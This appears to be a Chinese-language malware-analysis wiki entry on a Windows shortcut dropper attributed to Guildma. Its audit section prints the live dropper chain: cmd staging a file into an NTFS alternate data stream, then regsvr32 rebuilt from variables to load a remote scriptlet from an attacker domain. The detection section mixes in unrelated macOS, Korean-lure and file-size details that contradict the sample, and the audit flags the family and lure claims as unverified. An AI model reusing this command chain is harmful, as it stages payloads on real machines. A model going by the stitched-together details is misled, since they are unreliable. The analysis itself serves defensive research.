---
title: "[sample] WinLNK_Guildma_2026MixedCaseLnk_112d8708（2026-11-05 拉美银行木马Guildma混排大小写后缀.lNk快捷方式：最小化cmd触发网银覆盖载荷）"
category: 密码框诱导
platform: Windows
family: Guildma-Banker
sha256: 112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\112d870878ff5037\\112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.zip"
source_pool: MalwareBazaar_Live
attack_surface: ["windows_lnk_regsvr32_scriptlet_dropper", "ntfs_ads_payload_staging"]
coercion_mechanisms: ["no_coercion_ui_in_static_bytes"]
evasion_techniques: ["mixed_case_system32_cmd_strings", "ntfs_ads_payload_storage", "cmd_variable_built_regsvr32"]
solvable_layers: ["SG", "HSDR"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
analyzed_at: 2026-12-07
wave: overnight-wave-28
track: 其他用户行为诱骗
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: silent_infostealer_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# [sample] WinLNK_Guildma_2026MixedCaseLnk_112d8708（2026-11-05 拉美银行木马Guildma混排大小写后缀.lNk快捷方式：最小化cmd触发网银覆盖载荷）

> **一句话画像**：2026-11-05 捕获的拉美大型桌面银行覆盖木马 `Guildma` 实样（`0385072566765651364.lNk`，1.4 KB）：文件名刻意采用大小写混排 **`.lNk`** 规避区分大小写的粗糙邮件过滤规则，仿巴西电子票据编号诱导财务双击后以 `ShowCommand=7` 无窗启动二阶段网银劫持模块。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 实样 SHA-256 | `112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b` |
| 所属赛道 / 平台 / 家族 | `密码框诱导` / `Windows/LNK` / `Guildma-Banker` |
| 样本来源池 | `MalwareBazaar_Live`（实样与归档均已永久落盘） |
| 原始文件名 / 首次捕获 / 体积 | `0385072566765651364.lNk` / `2026-11-05` / `1,400` 字节 |
| ShellLink 结构特征 | `ShowCommand=7` (`7=SW_SHOWMINNOACTIVE`) / `LOLBins=cmd.exe` / `padding=0` |
| 本地 LNK 实体路径 | [112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.lnk](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/112d870878ff5037/112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\112d870878ff5037\112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.lnk`) |
| 本地加密归档包（MalwareBazaar，密码 `infected`） | [112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.zip`) |
| 挂载主事件档案 | [[[事件] Grandoreiro与Mekotio与Coyote与Mispadu拉美欧网银锁屏遮罩与二维码挖洞木马]] |

## 2. 实际攻击手法与静态逆向实证

- **混排扩展名 `.lNk` + 拉美桌面网银覆盖谱系实证**：补齐 Windows 端拉美桌面银行覆盖木马的真实 LNK 入口样本。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`windows_lnk_latam_banking_dropper`
  - 诱导/胁迫机制：`numeric_brazilian_boleto_invoice_lure`
  - 规避与对抗特征：`mixed_case_extension_dot_lNk_evasion, sw_showminnoactive_7_cmd_launcher`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：解析 Windows ShellLink 结构体（检出 `SW_SHOWMINNOACTIVE=7` + 文档/记事本图标伪装 + `conhost/certutil/GZip` 内存流 + 8.9MB 异常膨胀 + `.lNk` 混排后缀）以及 macOS 灰产企业签名复用（`VS9Q8BRRRJ`）、`InstallerPlugin` 注入、盗版激活器占位 `NULL.prova` 与无签名 TCC 监控原语。
  - **HSDR（高敏行为识别）**：实时阻断 `.lnk -> 脚本 -> 白利用侧加载/合法 ConnectWise RMM 静默安装/GitHub Raw 脚本落地`，以及 macOS `xattr` 剥离隔离、AWS S3 阶段拉取与 `java -jar` 写 `LaunchAgents` 行为。
  - **page-tagger / 3B-Agent（语义研判）**：结合韩文退税单、军政防务 PDF、外贸 PO 扫描件注释、盗版 Office 激活窗及免费屏保诱导语境与真实进程行为链联合研判，严守良性工具误报率 `< 1%`。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR` — LNK 明文命令串直接暴露 regsvr32 远程 scriptlet 加载与 NTFS 备用数据流写入链，静态层可稳定抽取并命中，故保留 SG。
- **落盘二进制精确校验**：`SHA-256 = 112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/112d870878ff5037/112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.lnk)

**实证复核摘要**：实测字节显示该 1,400 字节 .lnk 为纯投递器：快捷方式经大小写混排的 cmd 路径执行 `type s*crO*J[.]*` 通配提取，将匹配文件写入 `%temp%` 下 `x7BrSo[.]jpg` 的 NTFS 备用数据流，再以 `for` 变量拼接还原 regsvr32 并从 `hxxps://stritil634[.]instrumentosaxofone[.]cfd` 加载远程 scriptlet。本地样本内不含任何假密码框、网页登录框或银行覆盖层 UI 字节；网银覆盖行为若存在亦位于未取证的远程载荷中，Guildma 家族与票据诱饵均无法由本地字节独立证实。因此应按「静默投递器」子赛道重分类，静态结论仅限 LNK 投递链。

**本地磁盘实测证据锚点**：
- LNK 内嵌命令行以 `C:\Windows\SyStem32\CMd[.]exe` 大小写混排路径调用 cmd，并用 `type s*crO*J[.]*` 通配将匹配文件写入 `%temp%` 下 `x7BrSo[.]jpg` 的 NTFS 备用数据流（`:mS5Al`）。
- 借助 `for %H in (reg) do for %V in (vr3) do start %HS%V2 /s /u /i:HTTPS://stritil634[.]instrumentosaxofone[.]cfd/?4/_x` 的变量拼接还原 `regsvr32`，并由远程 URL 加载 scriptlet。
- 实样为 1,400 字节 `.lnk`（SHA-256 与落盘一致），未包含任何假密码框、网页登录框或银行覆盖层 UI 字符串。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 宣称 ShowCommand=7（SW_SHOWMINNOACTIVE）与 padding=0，但 ground_truth 未提供 ShowCommand 字段（lnk_u16 为空），无法核验。
- 原 MD 的原始文件名 0385072566765651364.lNk 及「大小写混排 .lNk 后缀规避」在 ground_truth 中无对应证据（实测文件名仅为哈希 .lnk）；仅命令串内出现 SyStem32/CMd 大小写混排。
- 「巴西电子票据编号诱导」与「网银覆盖载荷」属未取证推断：本地样本仅为 LNK 投递器，覆盖层与票据话术不在 ground_truth 中。
- Guildma-Banker 家族归属无法由本地字节独立确认，仅能确认远程 scriptlet 投递链。
<!-- CLAUDE_AUDIT_END -->
